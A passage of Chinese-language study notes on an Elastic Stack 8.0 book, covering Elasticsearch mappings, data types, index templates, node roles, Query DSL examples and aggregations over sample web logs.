示例：往一个全新（无 mapping）的索引写 `{year:2021, city:"Brisbane", country:"Australia", population_M:2.28}`，会创建 4 个字段：

| 字段 | 动态推断出的类型 |
|---|---|
| `year` | `long` |
| `city` | `text`，并**自动附带一个 `city.keyword` 的 keyword 子字段** |
| `country` | `text`，并自动附带 keyword 子字段 |
| `population_M` | `float` |

> [!warning] 原文笔误（p76）
> 原书写 `country, defined as a text field with an additional field called **city.keyword**` —— 这里应为 **`country.keyword`**（写成了上一个字段的名字）。**属原文笔误**。

```json
// 验证
GET my-index/_mapping
```

**动态映射翻车示例**（p78）：

```json
POST my-index/_doc/
{
  "year": "2021",
  "city": "Perth",
  "country": "Australia",
  "population_M": "1.95 million"   // ← 不是 float 了
}
```

→ ES 抛 **mapping error**（因为 `population_M` 已被映射为 `float`）。

> [!warning] 易错点：mapping 不可原地修改
> **Index mappings 一旦添加就不能被移除或更改**。要修复错误/次优的 mapping，必须**把数据 reindex 到另一个 mapping 定义正确的索引**。
> 因此：**一旦索引 schema 已知，就应该显式定义 mapping**。

**显式映射**（p78）：

```json
PUT my-explicit-index
{
  "mappings": {
    "properties": {
      "year":         { "type": "integer" },
      "city":         { "type": "keyword" },
      "country":      { "type": "keyword" },
      "population_M": { "type": "float" },
      "attractions":  { "type": "text" }
    }
  }
}
```

```json
POST my-explicit-index/_doc
{
  "year": "2021",
  "city": "Melbourne",
  "country": "Australia",
  "population_M": 4.936,
  "attractions": "Queen Victoria markets, National Gallery of Victoria, Federation square"
}
```

> [!info] 建议复习原书图表：第 77 页 - 图 3.4 Index mappings for my-index
> 核心结论：`text` 字段被动态映射时会**自动生成一个 `.keyword` 子字段**（`ignore_above` 默认 256）——这就是"为什么我既能全文搜又能精确聚合"的原因；**显式声明 `keyword` 则不会有 `.keyword` 子字段**。

###### Data types（p79）

完整清单：`https://www.elastic.co/guide/en/elasticsearch/reference/8.0/mapping-types.html`

| 类型 | 用途 | 例子 |
|---|---|---|
| **keyword** | 字符串值，用于**过滤、排序、聚合**，**不是**全文搜索 | `country: Australia`、`http.status_code: 200` |
| **text** | 字符串值，需要**被分析（analyzed）**，用于**全文搜索** | `author_bio`、`city_description` |
| **numeric**（integer/long/double/float） | 数值；支持 `min`/`max`/`avg` 等**指标聚合**与**范围过滤** | `http.response_time_ms: 324`、`monthly_sales_aud: 40000`、`population_M: 3.41` |
| **date** | 三种表示：① **epoch 毫秒（long）** ② **epoch 秒（integer）** ③ **格式化字符串**（如 `yyyy-MM-dd HH:mm:ss`） | `@timestamp: 2020-12-23T03:53:36.431Z`、`event.start: 1610755518293`、`event.end: 1610755554` |
| **ip** / **ip_range** | 合法 IPv4/IPv6 存 `ip`；**CIDR 网段**存 `ip_range` | `source.ip: 10.53.0.1`、`destination.ip: 2001:0db8:85a3:...`、`source.subnet: 10.53.0.0/16` |
| **boolean** | 真假值；接受 JSON `true/false`，也接受**字符串** `"true"/"false"` | `event.allowed: false`、`user.is_admin: true` |
| **geo_point** | 经纬度对。最简单表示是含 `lat`/`lon` 的对象 | `source.geo_location: {"lat":41.12,"lon":-71.34}`、`merchant.business_location: [-21.13, 30.10]` |
| **object** | 内部对象，**默认类型**（字段含子字段时自动就是 object） | — |
| **array** | 多值；**无需在 mapping 中声明，也没有 array 数据类型**；任何类型的字段都能存多个值 | `tags: ["Production","Web Server","Apache"]` |
| **nested** | 对象数组，**保留每个对象的上下文**供查询 | 见下 |
| **join** | 在同一索引内建立**父/子关系** | 见下 |

> [!warning] 易错点：keyword vs text（最高频考点）
> - **keyword**：**必须完全匹配**。`country: Australia` 命中，**`country: australia` 不命中**（大小写敏感、不分词）。
> - **text**：会被 **analysis** 处理以优化全文搜索；**默认使用标准英文分析器**。text analysis 与自定义 analyzer 详见第 10 章。
> - 想"既能搜又能聚合" → 用 `text` + `.keyword` 多字段（multi-field），或用动态映射的默认行为。

> [!note] date 的两个注意点（p81）
> 1. date 字段**可配置接受多种格式**。
> 2. **正确映射 date 对实现高效的时间查询与基于时间画直方图至关重要**。
> 3. **ES 中的日期应以 UTC 时区存储**；Kibana 通常会**根据浏览器把 UTC 映射为本地时区**显示。

> [!note] ip 的价值
> 把字段映射为 `ip` 后，就能**基于子网范围轻松搜索/过滤数据**（例如查 `10.53.0.0/16`）。

**geo_point 支持的用例**（p82）：

1. 按与另一个 geo_point 的**距离**、或在**bounding box 内**过滤文档
2. 按与某 geo_point 的**距离排序**
3. 聚合文档以在**地图上可视化区域**

**object 的扁平化（flattening，p82-83）**（必背）：

ES **默认把 object 的 key 扁平化**。原文档：

```json
{
    "event": { "type": "http", "status": "complete" },
    "http":  { "response": { "code": 500 }, "version": "1.1" },
    "@timestamp": "2020-12-23T03:53:36.431Z"
}
```

内部扁平化为：

```json
{
  "event.type": "http",
  "event.status": "complete",
  "http.response.code": 500,
  "http.version": "1.1",
  "@timestamp": "2020-12-23T03:53:36.431Z"
}
```

> [!note] ECS 大量使用 object 这种点号记法，把事件映射到它的各类 schema 上。

**array 的规则**（p83）：

- **数组只容纳单一数据类型**；映射为 string 的字段只能接受**全为字符串**的数组。
- 若数组元素类型不同，**只有能强制转换（coerce）成已映射类型**时才能索引成功。
- coercion 设置：`https://www.elastic.co/guide/en/elasticsearch/reference/8.0/coerce.html`

**数组 + 对象 = 关系丢失**（p84，nested 的动因）：

```json
{
  "product": "Toyota Corolla",
  "stores": [
    { "suburb": "Carlton",  "capacity": 150 },
    { "suburb": "Newtown",  "capacity": 20  },
    { "suburb": "Fitzroy",  "capacity": 40  }
  ]
}
```

内部扁平化为：

```json
{
  "product": "Toyota Corolla",
  "stores.suburb":   ["Carlton", "Newtown", "Fitzroy"],
  "stores.capacity": [150, 20, 40]
}
```

> [!warning] 这正是 object 的致命缺陷
> 扁平化后，**"Carlton 对应 150" 这个配对关系丢失了** —— 依赖该关系的查询无法正确执行。**`nested` 类型就是为解决这个问题而设计的。**

###### nested（p85）

- `nested` 允许索引**对象数组**，并**为每个对象保留上下文**供查询。
- 由于其内部表示方式，**标准查询函数在 nested 字段上不工作** → 必须用 **nested query 语法**。
- 参考：`https://www.elastic.co/guide/en/elasticsearch/reference/8.0/query-dsl-nested-query.html`

> [!warning] nested 的三个代价（p85 Note，必背）
> 1. **nested 字段中的每个对象都作为一个独立文档**索引在内部数据结构中 → **大的 nested 数组会产生大量索引操作**。
> 2. **在 Kibana 中可视化 nested 数据目前不支持。**
> 3. **nested 会影响搜索性能**；性能敏感处应把文档**反规范化（denormalize）**。

```json
PUT stores
{
  "mappings": {
     "properties": {
        "suburb":  { "type": "keyword" },
        "product": { "type": "nested" }
      }
   }
}
```

```json
POST stores/_doc
{
   "suburb":"Carlton",
   "product":[
      { "product":"i20 Hatch", "quantity":21 },
      { "product":"i30 Sport", "quantity":300 }
   ]
}

POST stores/_doc
{
   "suburb":"Fitzroy",
   "product":[
      { "product":"Mustang",   "quantity":10 },
      { "product":"i20 Hatch", "quantity":10 }
   ]
}
```

查询 1：找出所有卖 Mustang 的门店：

```json
GET stores/_search
{
  "query": {
    "nested": {
      "path": "product",
      "query": {
        "bool": {
          "must": [
            {"match": {"product.product.keyword": "Mustang"}}
          ]
        }
      }
    }
  }
}
```

→ 返回 Fitzroy 门店及其库存。

查询 2：找出 i30 Sport 库存**少于 50** 的门店：

```json
GET stores/_search
{
  "query": {
    "nested": {
      "path": "product",
      "query": {
        "bool": {
          "must": [
            { "match": { "product.product.keyword": "i30 Sport" } },
            { "range": { "product.quantity": { "lt": 50 } } }
          ]
        }
      }
    }
  }
}
```

→ **无命中**（因为 Carlton 的 i30 Sport 是 300 台，不是 <50；Fitzroy 根本没有 i30 Sport）。

> [!info] 建议复习原书图表：第 87 页 - 图 3.5 Search results for "Mustang"；第 89 页 - 图 3.6 Search results showing no hits
> 核心结论：**nested 查询的 `must` 是在"同一个内部 nested 文档"内求交的**——所以 "i30 Sport AND quantity<50" 才不会错误地把 Carlton(300) 和 Fitzroy(10 台 i20) 混在一起。这正是 object 扁平化做不到的。

###### join（p89）

- **`join` 数据类型**允许在一个索引内创建**文档间的父/子关系**。
- **所有关联文档必须位于索引内的同一个分片上。**

```json
PUT department-employees
{
  "mappings": {
    "properties": {
      "dept_id":       { "type": "keyword" },
      "dept_name":     { "type": "keyword" },
      "employee_id":   { "type": "keyword" },
      "employee_name": { "type": "keyword" },
      "doc_type": {
        "type": "join",
        "relations": {
          "department": "employee"
        }
      }
    }
  }
}
```

```json
// 父文档：部门
PUT department-employees/_doc/d1
{ "dept_id": "D001", "dept_name": "Finance", "doc_type": "department" }
PUT department-employees/_doc/d2
{ "dept_id": "D002", "dept_name": "HR",      "doc_type": "department" }
PUT department-employees/_doc/d3
{ "dept_id": "D003", "dept_name": "IT",      "doc_type": "department" }

// 子文档：员工（用 name + parent 指定父）
PUT department-employees/_doc/e1
{ "employee_id": "E001", "employee_name": "Sarah", "doc_type": { "name": "employee", "parent": "d3" } }
PUT department-employees/_doc/e2
{ "employee_id": "E002", "employee_name": "James", "doc_type": { "name": "employee", "parent": "d3" } }
PUT department-employees/_doc/e3
{ "employee_id": "E003", "employee_name": "Ben",   "doc_type": { "name": "employee", "parent": "d2" } }
```

查询 1：查 IT 部门的所有员工（用 `has_parent`）：

```json
GET department-employees/_search
{
  "query": {
    "has_parent": {
      "parent_type": "department",
      "query": {
        "term": { "dept_name": { "value": "IT" } }
      }
    }
  }
}
```

→ 返回 **2 条**（Sarah、James）。

查询 2：查 Ben 属于哪个部门（用 `has_child`）：

```json
GET department-employees/_search
{
  "query": {
    "has_child": {
      "type": "employee",
      "query": {
        "term": { "employee_name": "Ben" }
      }
    }
  }
}
```

→ 返回 **1 条**：HR 部门。

> [!info] 建议复习原书图表：第 92 页 - 图 3.7 Hits for employees working in the IT department；第 93 页 - 图 3.8 The department that Ben belongs to
> 核心结论：`has_parent` 查"子"、`has_child` 查"父"，**方向不要搞反**；且 join 只在**同一分片内**有效，代价远高于反规范化。

###### Index templates（p93）

**索引模板 是 index settings 与 mappings 的蓝图（blueprint）**。

**为什么需要**：一个数据源常被分散到多个索引。例：

- `firewall-logs-10.12.2020`、`firewall-logs-11.12.2020`、`firewall-logs-12.12.2020` —— **防火墙日志按天**建索引
- `password-resets-11.2020`、`password-resets-12.2020` —— **密码重置日志按月**建索引（量小）

手动跨索引一致地管理 mapping/settings **容易出错**；而且**最好让 **Logstash** 这类 ETL 客户端能根据事件日期自动建索引，而无需知道该用什么 mapping/settings**。

**模板可按索引名自动应用到新索引**：

```json
PUT _index_template/logs-firewall
{
  "index_patterns": [
    "firewall-logs*"
  ],
  "template": {
    "settings": {
      "number_of_shards": 2
    },
    "mappings": {
      "properties": {
        "@timestamp":    { "type": "date" },
        "source.ip":     { "type": "ip" },
        "destination.ip":{ "type": "ip" },
        "event.action":  { "type": "keyword" },
        "user.name":     { "type": "keyword" },
        "client.bytes":  { "type": "double"}
      }
    }
  }
}
```

```json
// 写入文档即自动建索引，模板生效
POST firewall-logs-10.12.2020/_doc
{
  "@timestamp": "2020-12-23T03:53:36.431Z",
  "source.ip": "10.12.100.2",
  "destination.ip": "10.15.10.2",
  "event.action": "deny",
  "user.name": "bob",
  "client.bytes": 2
}

// 查看新建索引
GET firewall-logs-10.12.2020
GET firewall-logs-10.12.2020/_search
```

> [!info] 建议复习原书图表：第 96 页 - 图 3.9 The index mappings and settings for the firewall-logs index
> 核心结论：新建的 `firewall-logs-10.12.2020` **自动带上了模板里的 2 主分片与 6 个 ECS 字段的 mapping** —— 这就是"**ETL 客户端无需知道 schema**"的实现方式，也是 ECS 落地的关键机制。

#### 3.3 Elasticsearch nodes（p97）

- 一个 **Elasticsearch node = 一个运行中的 ES 实例**。
- **一台物理机或虚拟机可以跑多个 ES 实例/节点**（只要资源足够）。
- 节点在集群中承担**多种角色**，角色可**按需精细控制**。

##### 3.3.1 Master-eligible nodes（p97）

- 参与 **master 选举**；**任一时刻只有一个节点被选为 active master**。
- **active master 负责**：跟踪集群中其他节点、**索引的创建或删除**、**根据需求/约束把分片分配到节点**、**应用集群设置**等。
- **master 角色通常不太耗资源**，小集群里可与其他角色**共存**于同一节点。

**何时该用专用 master 主机**（两条判据）：

1. 现有节点**资源利用率高**，尤其在服务重型索引/搜索操作时。
2. 集群**含 10 个或更多节点**（作为通用经验法则）——此时 master 的管理开销需要**专用资源**。

> [!warning] 高可用铁律：master-eligible 节点数必须是奇数、至少 3 个
> - 要有**多于 1 个** master-eligible 节点以防硬件故障。
> - **只有 2 个会有问题**：分布式系统中**一台故障后无法形成 quorum（做决策所需的最小节点数）**。
> - 因此**高可用集群推荐 3 个 master-eligible 节点**。

##### 3.3.2 Voting-only nodes（p97）

- 背景：**未被选中的 master-eligible 节点不做任何有用的工作** → 为**降低基础设施成本**，可以把其中一个 master-eligible 节点**换成 voting-only 节点**。
- voting-only 节点**参与选举投票（充当 tie-breaker 决胜票）**，但**不会被选为 master**。
- 该角色**轻量**，**最低 CPU 和内存即可胜任**；**也可跑在 data 或 ingest 节点上**。

##### 3.3.3 Data nodes（p98）

- **托管构成索引的分片**，并**响应读/写请求**（读请求包括 **query 和 aggregation**）。
- 取决于索引数据量，需要**充足的 JVM heap、CPU 和磁盘存储**。
- **加 data 节点** → 水平扩展**索引/搜索吞吐**并执行**数据留存（retention）**。

**数据分层（data tiers）** —— data 节点可属于集群中某个特定 tier，以利用**不同的硬件 profile 与价格因素**。日志、安全、可观测性用例中，**文档通常有相应的生命周期**：

| Tier | 节点角色名 | 硬件 | 行为 |
|---|---|---|---|
| **Hot** | `data_hot` | **快速 SSD/NVMe 盘** | 支撑**高吞吐的索引与搜索** |
| **Warm** | `data_warm` | **更高数据密度 / 更慢（更便宜）的盘** | **不再写入新文档**，但仍**可按需查询**（响应时间可能更长） |
| **Cold** | `data_cold` | **更慢的磁介质 / 网络附加卷** | 存**不常访问**的数据；为**满足留存策略/标准**而保留，**日常很少查询** |

> [!info] 建议复习原书图表：第 98 页 - 图 3.10 Node data tiers in Elasticsearch
> 核心结论：**数据在索引的整个生命周期中可跨 tier 迁移**——写入 → hot → warm → cold。这是第 4 章 **ILM** 与第 13 章分层架构的物理载体。

##### 3.3.4 Ingest nodes（p99）

- **运行与索引请求关联的 Ingest Pipeline**。
- ingest pipeline 由 **processor** 组成，**在文档被索引并存储到 data 节点之前**对 incoming 文档做转换。
- **若用了 **Logstash** 这类 ETL 工具、且 pipeline 转换很少**，ingest 节点可以**与 data 节点跑在同一主机**。
- **若需要资源密集的 ingest pipeline**，则用**专用 ingest 节点**。

##### 3.3.5 Coordinator nodes（p99）

- **所有 ES 节点默认都承担 coordination 角色**。协调节点负责：把搜索/索引请求**路由到合适的 data 节点**，并在返回客户端前**合并来自多个分片的搜索结果**。
- **coordinator 角色相当轻量**，且**集群中所有节点某种程度上都必须执行该角色** → **一般不建议使用专用 coordinator 节点**。
- 摄入与搜索的性能瓶颈通常应通过**加 data 节点**（或**加 ingest 节点**，若 pipeline 很重）来缓解，而不是加专用 coordinator。

##### 3.3.6 Machine learning nodes（p99）

- 运行 **ML job** 并处理 ML 相关 API 请求。
- ML job **相当耗资源**（**主要 CPU 密集**，因为模型有内存上限），**跑在专用节点上会受益**。
- ML job 在给模型喂输入时，可能在 data 节点上产生**资源密集的搜索请求**。
- **加 ML 节点** → 扩展跑 job 的容量；**加/扩 data 节点** → 缓解来自 ML 输入操作的负载。

> [!note] p99 Note
> **机器学习是付费订阅特性**；可通过**启用试用许可证**来学习和测试 ML 功能。

#### 3.4 Elasticsearch clusters（p100）

**集群形成流程**（节点启动时）：

1. 节点启动 → 发起集群形成过程，**尝试发现 master-eligible 节点**。
2. 若有**先前集群状态信息** → 取出其中的 master-eligible 节点列表。
3. 把**节点上配置的 seed hosts** 也加入该列表，然后逐一检查是否为 master-eligible。
4. 若找到 master-eligible 节点 → 向它发送**所有已发现的 master-eligible 节点列表**；对方**回发它所知道的所有节点列表**。
5. 对集群中所有节点**重复该过程**。
6. **所有节点必须有相同的 `cluster.name` 属性**才能加入并参与集群。
7. **一旦发现足够多的 master-eligible 节点形成 quorum** → 选举产生 **active master** → 由它**对集群状态与变更做决策**。

#### 3.5 Searching for data（p100）

##### 3.5.1 Indexing sample logs（p100）

把 **Apache web access logs** 灌进 ES 的 7 步：

```bash
# 1. 进入 Chapter3/searching-for-data 目录，查看原始数据
head web.log

# 2. load.sh 会加载两样东西：
# (a) 索引模板 web-logs-template —— 定义符合 ECS 的 mapping 与 settings
cat web-logs-template.json
# (b) ingest pipeline web-logs-pipeline —— 把日志解析转换成 ECS
cat web-logs-pipeline.json

# 3. 运行 load.sh（按提示输入 ES 集群 URL；若开了安全用 elastic 用户名密码；无认证则留空）
./load.sh
```

```bash
# 4. 下载 Logstash tar 包（以 darwin-x86_64 为例）
wget https://artifacts.elastic.co/downloads/logstash/logstash-8.0.0-darwin-x86_64.tar.gz
tar -xzf logstash-8.0.0-darwin-x86_64.tar.gz

# 5. 编辑 web-logs-logstash.conf，更新 ES host / user / password

# 6. 运行 Logstash 摄入数据（Debian/RPM 包安装时可执行文件在 /usr/share/logstash）
/usr/share/bin/logstash -f web-logs-logstash.conf < web.log

# 7. 确认数据
GET web-logs/_count
GET web-logs/_search
```

> [!note] 关键设计点（p102）
> 该 Logstash pipeline **用 stdin 接收事件、输出到 ES**；**消息的解析与转换由 ES 上的 ingest pipeline 完成**（通过 output 的 `pipeline` 参数指定）。
> 第 7 章会用 **Logstash 自身**做同样的转换——**这是两种转换路径的对照，值得横向比较**。

> [!info] 建议复习原书图表：第 101 页 - 图 3.11 Components successfully loaded into Elasticsearch；第 102 页 - 图 3.12 Logstash pipeline configuration file；第 103 页 - 图 3.13 web-logs 索引的文档数与命中
> 核心结论：`web-logs` 索引最终约含 **20,730 个文档**。
> 另外注意原书第 6 步写的路径是 `/usr/share/bin/logstash` —— 按正文描述 Logstash 可执行文件在 **`/usr/share/logstash`** 目录，**两处路径表述不一致**（疑为笔误，实际常见路径为 `/usr/share/logstash/bin/logstash`）。

##### 3.5.2 Running queries on your data（p104）

- 用 **`_search` API** 搜索；可对**匹配某个 index pattern 的一个或多个索引**发起搜索请求。
- ES 查询用 **Query DSL** 描述。完整参考：`https://www.elastic.co/guide/en/elasticsearch/reference/8.0/query-dsl.html`

**场景 1 —— 找出所有 HTTP 响应码为 200 的事件**（用 `term` 查询，作用在 `http.response.status_code`）：

```json
GET web-logs/_search
{
 "query": {
    "term": {
      "http.response.status_code": { "value": "200" }
    }
  }
}
```

→ 返回**大量命中（超过 10,000）**。

**场景 2 —— 请求方法是 POST 且响应码非 200**（用 `bool` 复合查询 + `must` / `must_not`）：

```json
GET web-logs/_search
{
  "query": {
    "bool": {
      "must_not": [
        { "term": { "http.response.status_code": { "value": "200" } } }
      ],
      "must": [
        { "term": { "http.request.method": { "value": "POST" } } }
      ]
    }
  }
}
```

→ 返回 **22 条**命中。

**场景 3 —— 文档中同时出现 `refrigerator` 和 `windows`**（`match` 查询 + `"operator": "and"`）：

```json
GET web-logs/_search
{
  "query": {
    "match": {
      "event.original":{
        "query": "refrigerator windows",
        "operator": "and"
      }
    }
  }
}
```

**场景 4 —— Windows 用户浏览 refrigerator 相关页面**（`bool` + 两个 `match`）：

```json
GET web-logs/_search
{
  "query": {
    "bool": {
      "must": [
        { "match": { "url.original.text": "refrigerator" }},
        { "match": { "user_agent.os.full.text": "windows" }}
      ]
    }
  }
}
```

→ 返回 **4 条**命中。

**场景 5 —— 来自 South Africa、Ireland 或 Hong Kong 的事件**（`terms` 查询）：

```json
GET web-logs/_search
{
  "query": {
    "terms": {
      "source.geo.country_name": [
        "South Africa",
        "Ireland",
        "Hong Kong"
      ]
    }
  }
}
```

**场景 6 —— 来自 Pars Online PJS 和 Respina Networks & Beyond PJSC 两家运营商 IP 的事件**（`terms` + **index lookup**）：

思路：**建一个索引存运营商名单**，而不是把名单写死在查询里 —— **当需要搜索的词项列表很大时，这种方式很有用**。

```json
// 建名单索引
PUT telcos-list
{
  "mappings": {
    "properties": { "name": { "type": "keyword" }}
  }
}

// 存入待搜索的词项列表
PUT telcos-list/_doc/1
{
  "name":   ["Pars Online PJS", "Respina Networks & Beyond PJSC"]
}
```

```json
// 用 index lookup 做 terms 查询
GET web-logs/_search
{
  "query": {
    "terms": {
        "source.as.organization.name": {
            "index" : "telcos-list",
            "id" : "1",
            "path" : "name"
        }
    }
  }
}
```

→ 返回 **1,538** 条命中。

> [!note] 核心考点：`term` vs `terms` vs `terms lookup`
> - `term`：**单个**精确值匹配
> - `terms`：**多个**值，命中任一即可（OR 语义）
> - `terms` + `index/id/path`：**词项列表从另一个索引的某文档的某字段读取** —— 解决"词表很大/经常变"的问题，改词表无需改查询。

**场景 7 —— HTTP GET 且响应体大于 100,000 字节**（`bool` + `term` + `range`）：

```json
GET web-logs/_search
{
  "query": {
    "bool": {
      "must": [
        { "term":  { "http.request.method":     { "value": "GET" }}},
        { "range": { "http.response.body.bytes": { "gte": 100000 }}}
      ]
    }
  }
}
```

> [!tip] Query DSL 速查（第 3 章出现的全部语法）
> | 查询 | 语义 | 本章出现位置 |
> |---|---|---|
> | `term` | 精确匹配单个值（**不分析**） | 场景 1、2、7 |
> | `terms` | 多值匹配 / index lookup | 场景 5、6 |
> | `match` | 全文匹配（**会分析**），可加 `"operator":"and"` | 场景 3、4 |
> | `range` | 范围（`gte`/`lt`/…） | 场景 7、nested 案例 |
> | `bool` | 复合：`must` / `must_not` / `should` / `filter` | 场景 2、4、7 |
> | `nested` | 在 nested 对象内查询，需指定 `path` | nested 案例 |
> | `has_parent` / `has_child` | join 父子查询 | join 案例 |
> | `wildcard` | 通配符（第 4 章 Watcher 用例会用到 `*amazon.com*`） | — |

#### 3.6 Summary（p111）

> [!question] 第 3 章自测
> 1. 2 主 1 副、2 主 2 副 分别共几个分片？主副分片在读写上的区别？
> 2. 每个分片建议多大？搜索型 vs 日志型用例分别倾向大分片还是小分片？
> 3. `_index` / `_id` / `_source` / `_type` 各是什么？`_type` 何时弃用、弃用后值是什么？
> 4. 显式 `_id` 与自动生成 `_id` 的性能差异及原因？
> 5. 动态映射推断：`year:2021`、`city:"Brisbane"`、`population_M:2.28` 分别推断成什么类型？
> 6. mapping 能不能改？改不了怎么办？
> 7. keyword vs text 的区别？`country: australia` 能不能命中 `Australia`？
> 8. date 有哪三种表示？应以什么时区存储？
> 9. object 扁平化会带来什么问题？nested 怎么解决？nested 的三个代价？
> 10. join 的前提条件？`has_parent` 和 `has_child` 分别查父还是查子？
> 11. 索引模板解决什么问题？`index_patterns` 怎么匹配？
> 12. 6 种节点角色分别干什么？为什么建议 3 个 master-eligible？voting-only 的作用？
> 13. hot / warm / cold 三个 tier 的硬件与写入/查询特征？
> 14. 为什么不推荐专用 coordinator 节点？
> 15. 集群形成的完整流程（7 步）？
> 16. `term` / `terms` / `terms lookup` 的区别？各举一个本章用例。

---

### 第 4 章 Leveraging Insights and Managing Data on Elasticsearch（p113）

> [!abstract] 本章主线
> 四个主题：**用聚合做分析洞察** → **用 **ILM** / data stream 管理时序数据生命周期** → **用 **Ingest Pipeline** 处理入库数据** → **用 Watcher 响应数据变化**。
> 一句话概括：**从"能查到"升级到"能总结、能老化、能加工、能自动响应"**。

> [!tip] 本章覆盖（p113）
> - Aggregating data for analytical insights
> - Managing the life cycle of time series data
> - Manipulating data using ingest pipelines
> - Responding to changes in data with Watcher

#### 4.1 Technical requirements（p114）

代码在仓库的 **`Chapter04`** 文件夹：
`https://github.com/PacktPublishing/Getting-Started-with-Elastic-Stack-8.0/tree/main/Chapter4`

> [!note] 本章**建立在第 3 章的工作之上**（沿用 `web-logs` 索引与 sample 数据）。

#### 4.2 Getting insights from data using aggregations（p114）

**为什么需要聚合**：检索出符合条件的文档只是问题的第一部分。例：分析师想知道 web 服务器某天服务了多少流量，按时间段查日志**仍可能返回数百万条事件**。聚合能把海量数据**汇总成更容易消费的东西**。

| 聚合类型 | 作用 |
|---|---|
| **Metric aggregations** | 在数值数据上计算指标：**count、sum、min、max、average** |
| **Bucket aggregations** | 按字段值把大数据集**分组**；可基于**区间（range）、日期（date）、词项在结果集中的频次（terms）**等建桶 |

完整清单：`https://www.elastic.co/guide/en/elasticsearch/reference/8.0/search-aggregations.html`

**聚合被哪些功能重度使用**（p114，说明聚合是"基础设施级"能力）：

1. **Kibana** 上的 **visualizations、dashboards、solution-specific applications**
2. **有监督与无监督 ML job**
3. **Transform jobs**（用于 **entity-centric indices**）

> [!note] 复合结构（p121）
> **Bucket 聚合可以包含子聚合**（子聚合又可以是 metric 或 bucket），从而进一步切片切块。

##### 4.2.1 示例：逐层细化（p115-120）

**第 1 步 —— 先查某时间段的日志**：

```json
GET web-logs/_search?size=0
{
  "query": {
    "range": {
      "@timestamp": {
        "gte": "2019-01-23T00:00:00.000Z",
        "lt": "2019-01-24T00:00:00.000Z"
      }
    }
  }
}
```

→ 约 **4,600** 条命中 —— **结果集太大，无法提供有意义的洞察**。

> [!note] `size=0` 的作用
> 让 ES **不返回单个文档**，只返回聚合结果 —— **分析大数据集时很有用**。
> **`_search` API 支持把部分设置放在 query parameter 里**（如 `size`），若你更喜欢也可以不写在 JSON body 里。

**第 2 步 —— 算一个指标（当天 web 服务器服务的总字节数）**：

```json
GET web-logs/_search?size=0
{
  "query": {
    "range": {
      "@timestamp": {
        "gte": "2019-01-23T00:00:00.000Z",
        "lt": "2019-01-24T00:00:00.000Z"
      }
    }
  },
  "aggs": {
    "bytes_served": {
      "sum": {
        "field": "http.response.body.bytes"
      }
    }
  }
}
```

> [!note] 请求的两段式结构（必背）
> - **`query` 部分**：定义**要返回哪些文档**（子集）
> - **`aggs` 部分**：定义**要在结果上执行什么聚合**

→ 约 **5,800 万（58 million）字节**。

> [!info] 建议复习原书图表：第 116 页 - 图 4.1 Sum of bytes sent per day
> 核心结论：**一个孤立的总数几乎没有洞察力**——必须继续下钻（drill down）才有意义。这是全书"分析思维"的第一课。

**第 3 步 —— 按小时分桶（嵌套聚合）**：

```json
GET web-logs/_search?size=0
{
  "query": { ... },
  "aggs": {
    "hourly": {
      "date_histogram": {
        "field": "@timestamp",
        "interval": "hour"
      },
      "aggs": {
        "bytes_served": {
          "sum": { "field": "http.response.body.bytes" }
        }
      }
    }
  }
}
```

→ 24 小时内得到 **24 个桶**。

**观察**（p118）：

- 流量最低点是 **12:00**
  - (a) 这在其他日子也一样吗？
  - (b) **是否数据的时区需要调整？** —— 电商网站**不会**在正午出现流量最低点。
- 流量最高点是 **19:00**，约为最闲小时的 **10 倍**。

**第 4 步 —— 扩到 2 天并换算成 KB（用 Painless script）**：

```json
GET web-logs/_search?size=0
{
  "query": { ... },
  "aggs": {
    "hourly": { ...  },
    "aggs": {
        "bytes_served": {
          "sum": {
            "field": "http.response.body.bytes",
            "script": { "source": "_value/(1024)" }
          }
        }
      }
    }
  }
}
```

> [!note] Painless（p119）
> ES 的脚本语言叫 **Painless**，可用于一系列支持脚本的功能。API 参考：
> `https://www.elastic.co/guide/en/elasticsearch/painless/8.0/painless-api-reference.html`

**观察**（p120）：

- 流量**每 24 小时呈现周期性**，两天都能看到类似的**正弦曲线（sinusoidal）**模式。
- 两天里**低谷期的平均流量都在 400-450 KB 左右**。

**第 5 步 —— 按浏览器（user_agent）拆分 Top 5**：

```json
GET web-logs/_search?size=0
{
  "query": { ... },
  "aggs": {
    "hourly": { ...  },
      "aggs": {
        "user_agents": {
          "terms": {
            "field": "user_agent.name",
            "size": 5
          },
          "aggs": {
            "bytes_served": { ... }
          }
       }
    }
  }
}
```

> [!info] 建议复习原书图表：第 117 页 - 图 4.2 Sum of bytes sent per hour；第 119 页 - 图 4.3 Sum of kilobytes sent per hour for 2 days；第 121 页 - 图 4.4 Bytes sent, broken down by browser
> 核心结论：**从"一天总量"→"按小时"→"两天对比"→"按浏览器 Top5"，每一层下钻都把一个"没法行动的数字"变成一个"能回答业务问题的图"**。这就是聚合的正确用法：metric 嵌在 bucket 里，bucket 再嵌 bucket。

#### 4.3 Managing the life cycle of time series data（p121）

**时序数据的三个特征**：

1. 多数机器数据源（**logs 和 metrics**）都带 **timestamp** 记录事件发生或被观测的时间
2. 这类数据**摄入后一般不再更新**
3. 信息的变化**一般以新事件的形式被记录**（**append-only**）

示例（传感器 `living_room` 的灯状态）：

```json
[
  { "sensor_name": "living_room", "lights_on": 1, "timestamp": "2021-02-14T00:00:00.000Z" },
  { "sensor_name": "living_room", "lights_on": 1, "timestamp": "2021-02-14T02:00:00.000Z" },
  { "sensor_name": "living_room", "lights_on": 0, "timestamp": "2021-02-14T07:00:00.000Z" },
  { "sensor_name": "living_room", "lights_on": 0, "timestamp": "2021-02-14T08:00:00.000Z" }
]
```

> [!info] 建议复习原书图表：第 122 页 - 图 4.5 Line chart showing the state of the sensor
> 核心结论：**状态变化被记录为"新事件"而不是"更新旧文档"** —— 这是时序数据在 ES 上建模的根本前提。

##### 4.3.1 The usefulness of data over time（p123）

- 文档**在发出并被索引进 ES 的那一刻最有价值**。
- 随着**传感器（数据源）数量增加**，数据量迅速累积，**在整个留存期内摄入并保留全部数据变得昂贵**。
- 但随着数据变老，**用例的时间敏感度降低** → **稍长的搜索响应时间（search latency）变得可以接受**（取决于数据有多老）。
- **这正是 data tier 发挥作用的地方**。

> [!info] 建议复习原书图表：第 123 页 - 图 4.6 Life cycle of a typical data source；第 124 页 - 图 4.7 Differences between the performance characteristics of data tiers
> 核心结论：**数据价值随时间单调衰减，而"可接受的搜索延迟"随时间单调上升** —— 两条曲线的交点就是分层（tiering）与 **ILM** 存在的经济学理由。

> [!warning] 易错点：不是所有数据都适用分层（p124，原书明确提醒）
